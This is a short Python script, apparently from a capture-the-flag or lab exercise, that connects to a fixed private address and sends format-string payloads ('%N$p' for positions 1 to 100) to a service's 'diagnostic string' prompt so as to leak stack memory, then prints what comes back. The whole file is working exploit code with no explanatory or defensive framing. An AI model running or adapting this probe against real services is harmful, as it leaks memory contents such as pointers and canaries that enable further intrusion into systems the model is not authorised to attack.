#!/usr/bin/env python3
import socket
import re

HOST = "172.31.102.101"
PORT = 10134


def one(fmt: bytes) -> str:
    with socket.create_connection((HOST, PORT), timeout=5) as s:
        s.settimeout(2)
        data = b""
        while b"Enter diagnostic string:" not in data:
            try:
                chunk = s.recv(4096)
            except socket.timeout:
                break
            if not chunk:
                break
            data += chunk
        s.sendall(fmt + b"\n")
        data = b""
        while b"Enter model name:" not in data:
            try:
                chunk = s.recv(4096)
            except socket.timeout:
                break
            if not chunk:
                break
            data += chunk
        return data.decode(errors="replace")


def main():
    for start in range(1, 101, 10):
        parts = []
        for i in range(start, start + 10):
            parts.append(f"{i}=%{i}$p".encode())
        payload = b"|".join(parts)
        print("=" * 80)
        print(payload.decode())
        out = one(payload)
        m = re.search(r"Diagnostic output: (.*?)\n\nEnter model name:", out, re.S)
        print(m.group(1) if m else out)


if __name__ == "__main__":
    main()
